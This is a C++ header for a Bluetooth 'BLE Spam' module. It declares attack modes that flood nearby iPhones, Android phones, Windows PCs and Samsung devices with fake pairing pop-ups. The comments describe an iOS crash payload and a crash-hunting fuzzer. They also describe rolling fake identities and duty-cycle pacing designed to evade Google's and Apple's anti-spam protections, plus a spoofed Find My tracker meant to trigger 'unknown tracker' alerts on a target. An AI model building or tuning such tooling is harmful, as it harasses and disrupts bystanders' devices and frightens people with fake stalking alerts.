/**
 * @file BleSpamModule.h
 * @brief "BLE Spam" — pop-up flooding across platforms. Broadcasts crafted BLE
 *        advertisement payloads that trigger pairing / setup pop-ups on nearby
 *        devices:
 *          - Apple Continuity (iOS/macOS): proximity-pair (AirPods/Beats) + nearby-action
 *            device-setup prompts  ("Sour Apple")
 *          - Apple iOS-17 crash variant  ("Bad Apple")
 *          - Google Fast Pair (Android)
 *          - Microsoft Swift Pair (Windows)
 *          - Samsung EasySetup (Galaxy Buds / Watch)
 *          - Kitchen Sink: all of the above, interleaved
 *
 * This is the ACTIVE pop-up suite, distinct from SpamModule (passive user-list name/SSID
 * broadcast). It reuses the same proven non-connectable rotating-NRPA advertising path and
 * runs BLE-only, so it coexists with the companion-app BLE link and is app start/stopped.
 *
 * Payload templates ported from open-source references (GPL-3.0 fl-BLE_SPAM by @Willy-JL /
 * @Spooks4576 / @ECTO-1A; furiousMAC/continuity; ECTO-1A/AppleJuice; Samsung EasySetup
 * research by @Spooks4576). See docs/BLE-SPAM-SUITE.md.
 *
 * Command IDs (BleSpamCommands.h): 0x77 START [attackType], 0x78 STOP, 0x79 STATUS.
 */
#ifndef BLE_SPAM_MODULE_H
#define BLE_SPAM_MODULE_H

#include <Arduino.h>

class BleSpamModule {
public:
    // Attack selector (wire value sent by the app in the 0x77 START payload).
    enum Attack : uint8_t {
        ATTACK_NONE        = 0x00,
        ATTACK_APPLE       = 0x01,  // Sour Apple: proximity-pair + nearby-action (iOS/macOS)
        ATTACK_APPLE_CRASH = 0x02,  // Bad Apple: iOS-17 crash advertisement
        ATTACK_FASTPAIR    = 0x03,  // Google Fast Pair (Android)
        ATTACK_SWIFTPAIR   = 0x04,  // Microsoft Swift Pair (Windows)
        ATTACK_SAMSUNG     = 0x05,  // Samsung EasySetup (Galaxy Buds / Watch)
        ATTACK_KITCHEN_SINK= 0x06,  // All protocols, interleaved
        ATTACK_FASTPAIR_REAL=0x07,  // STEALTH: a few STABLE fake devices (fixed addr + genuine
                                    // registered model each) to evade Google's anti-spoofing.
                                    // Device count = macHold tuning (1..16), cadence = intervalMs.
        ATTACK_FUZZ        = 0x08,  // CRASH-HUNT: malformed Continuity advertisements (length-field
                                    // mismatches, stacked inconsistent messages, truncation/oversize)
                                    // targeting the iOS parser-bug class. appleVariant = strategy;
                                    // deterministic seed + serial echo of each packet for repro.
        ATTACK_FASTPAIR_ROLL=0x09,  // SUSTAINED STEALTH: rolling-identity Fast Pair. Keeps only a
                                    // small cast (<=4, under the distinct-model clamp) on air, but
                                    // RETIRES each identity once it has dwelled long enough to fire
                                    // its half-sheet and replaces it with a FRESH genuine model from
                                    // a large pool not seen within the cooldown window — so new
                                    // arrivals keep coming faster than Google's per-model re-show
                                    // cooldown expires. Beats the ~10/min fixed-cast ceiling without
                                    // tripping the clamp. macHold = cast size, dwellSec = identity
                                    // lifetime, cooldownSec = per-model re-show window, intervalMs =
                                    // per-ad cadence.
        ATTACK_FASTPAIR_WATCH=0x0A, // Same rolling scheduler as 0x09 but the pool is genuine Fast Pair
                                    // WATCH models (TAG Heuer, TicWatch) — UNIVERSAL cards that render
                                    // on every GMS Android (not Samsung-only EasySetup). All watch
                                    // cards rotate. NOTE: rotating variety trips the detector fast
                                    // (~35s) — use 0x0B for a sustained watch flood.
        ATTACK_FASTPAIR_WATCH_FIXED=0x0B, // FIXED small cast of universal Fast Pair watch cards (no
                                    // rotation) — the sustain build. Pairs with duty-cycle pacing to
                                    // keep watch cards coming in waves for minutes. Tests whether a
                                    // watch card's longer on-screen dwell beats the earbud fixed cast.
        ATTACK_APPLE_FIXED  =0x0C,  // SUSTAINED SOUR APPLE: small fixed cast of STABLE-MAC Continuity
                                    // "devices", each fires its action popup then retires and a fresh
                                    // identity (new addr + next action code) rotates in. Mirrors the
                                    // Fast Pair rolling scheduler for iOS — tests whether iOS 17+ caps
                                    // by MAC churn/reputation (bypassable) vs a hard global limit.
        ATTACK_KITCHEN_STEALTH=0x0D,// GREAT KITCHEN SINK: rolling stealth Fast Pair as the sustained
                                    // Android backbone (evades the anti-spoof clamp, and Fast Pair
                                    // cards render on EVERY GMS Android incl. Samsung, so it lands on
                                    // Galaxy too) INTERLEAVED with churned Apple-action / Swift Pair /
                                    // Samsung ads (no clamp on those) — so iOS + Windows + Samsung are
                                    // all hit while Android keeps landing instead of decaying like
                                    // 0x06. macHold = FP cast size, dwellSec = identity lifetime,
                                    // intervalMs = per-ad cadence.
        ATTACK_TRACKER      =0x0E,  // UNKNOWN-TRACKER ALERT: broadcast an Apple Find My offline-
                                    // finding advertisement (OpenHaystack format: company 0x004C,
                                    // type 0x12, 22-byte advertised key, MAC derived from the key)
                                    // with a STABLE per-session key, so it looks like ONE separated
                                    // tracker persistently near the target. Trips Android's DULT /
                                    // "unknown tracker detected" + iOS "Found Moving With You" after
                                    // the moving-with-you heuristic. Slow by design (sustained
                                    // presence needed). intervalMs = advert cadence (spec ~2 s).
    };

    /// Start the pop-up flood for the given attack. BLE-only; keeps the app link.
    /// Stops any SpamModule name/SSID broadcast first (shared radio). Returns false on bad arg.
    static bool start(uint8_t attack);
    static void stop();

    /// Live tuning for max-popup research — applied immediately, no restart/reflash.
    ///   intervalMs : advertising cadence 5..250 ms (lower = more fresh-MAC ads/sec)
    ///   macHold    : ads broadcast per NRPA address before it rotates (1 = rotate every ad)
    ///   appleVariant: 0 prox(paired/battery) · 1 prox(new/setup) · 2 nearby-action · 3 cycle all
    static void setTuning(uint8_t intervalMs, uint8_t macHold, uint8_t appleVariant);
    static void setActionCode(uint8_t c);   // pin one Continuity action code (0 = round-robin)
    static uint8_t tuneIntervalMs();
    static uint8_t tuneMacHold();
    static uint8_t tuneAppleVariant();

    /// Stealth dwell (seconds, 0 = leave unchanged): in ATTACK_FASTPAIR_REAL, only ONE fake
    /// device is on air at a time; it is swapped for the next identity every `dwellSec`. This
    /// paces the flood under Google's "too many devices at once" spam clamp so each model
    /// fires its own half-sheet in turn. 0 dwell in the task = classic interleave.
    static void setDwellSec(uint8_t s);
    static uint8_t dwellSec();

    /// Rolling-identity cooldown (seconds, 0 = leave unchanged, clamped 5..120): in
    /// ATTACK_FASTPAIR_ROLL, a model retired from the stage will not be brought back on until
    /// this long has passed, so the replacement is always a genuinely fresh face the phone's
    /// per-model re-show cache hasn't seen. Default 45 s (measured per-model cooldown).
    static void setCooldownSec(uint8_t s);
    static uint8_t cooldownSec();

    /// Duty-cycle pacing for long-run sustain (applies to any attack): broadcast for `burstSec`,
    /// then go radio-silent for `quietSec`, repeating. The quiet gap lets a phone's rate /
    /// reputation accumulator decay so the anti-spam detector doesn't lock the flood out after
    /// ~1 min — popups keep arriving in waves over many minutes. burstSec = 0 → continuous (off).
    static void setPacing(uint8_t burstSec, uint8_t quietSec);
    static uint8_t burstSec();
    static uint8_t quietSec();

    static bool    isRunning();
    static uint8_t attack();
    static uint32_t packets();   // total advertisements emitted this session

    // Build one advertisement payload for `attack` into buf (>=31 bytes). Returns length,
    // or 0 on error. Public so a self-test / serial harness can verify the byte frames.
    static int buildPacket(uint8_t attack, uint8_t* buf);

private:
    static void task(void*);
};

#endif // BLE_SPAM_MODULE_H
